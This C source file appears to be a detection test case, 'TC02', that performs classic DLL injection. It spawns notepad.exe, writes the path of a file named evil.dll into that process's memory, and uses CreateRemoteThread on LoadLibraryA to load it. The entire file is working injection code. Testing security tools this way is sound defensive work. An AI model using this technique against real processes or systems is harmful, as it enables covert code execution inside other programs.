#include <windows.h>
#include <stdio.h>

int main() {
    printf("[*] TC02: Classic DLL Injection via LoadLibraryA\n");
    STARTUPINFOA si = { sizeof(si) };
    PROCESS_INFORMATION pi = { 0 };

    if (!CreateProcessA(NULL, (LPSTR)"notepad.exe", NULL, NULL, FALSE, 0, NULL, NULL, &si, &pi)) {
        printf("[-] Failed to create notepad process: %lu\n", GetLastError());
        return 1;
    }
    printf("[+] Spawned target notepad.exe (PID: %lu)\n", pi.dwProcessId);

    const char dll_path[] = "C:\\Elastic_Testing\\evil.dll";
    SIZE_T path_len = strlen(dll_path) + 1;

    LPVOID remote_buf = VirtualAllocEx(pi.hProcess, NULL, path_len, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!remote_buf) {
        printf("[-] VirtualAllocEx failed: %lu\n", GetLastError());
        TerminateProcess(pi.hProcess, 0);
        return 1;
    }

    SIZE_T written = 0;
    if (!WriteProcessMemory(pi.hProcess, remote_buf, dll_path, path_len, &written)) {
        printf("[-] WriteProcessMemory failed: %lu\n", GetLastError());
        TerminateProcess(pi.hProcess, 0);
        return 1;
    }

    HMODULE hKernel32 = GetModuleHandleA("kernel32.dll");
    LPVOID pLoadLibrary = (LPVOID)GetProcAddress(hKernel32, "LoadLibraryA");

    HANDLE hThread = CreateRemoteThread(pi.hProcess, NULL, 0, (LPTHREAD_START_ROUTINE)pLoadLibrary, remote_buf, 0, NULL);
    if (!hThread) {
        printf("[-] CreateRemoteThread for LoadLibrary failed: %lu\n", GetLastError());
        TerminateProcess(pi.hProcess, 0);
        return 1;
    }
    printf("[+] CreateRemoteThread -> LoadLibraryA('evil.dll') triggered (TID: %lu)\n", GetThreadId(hThread));

    WaitForSingleObject(hThread, 5000);
    CloseHandle(hThread);
    CloseHandle(pi.hThread);
    CloseHandle(pi.hProcess);
    return 0;
}
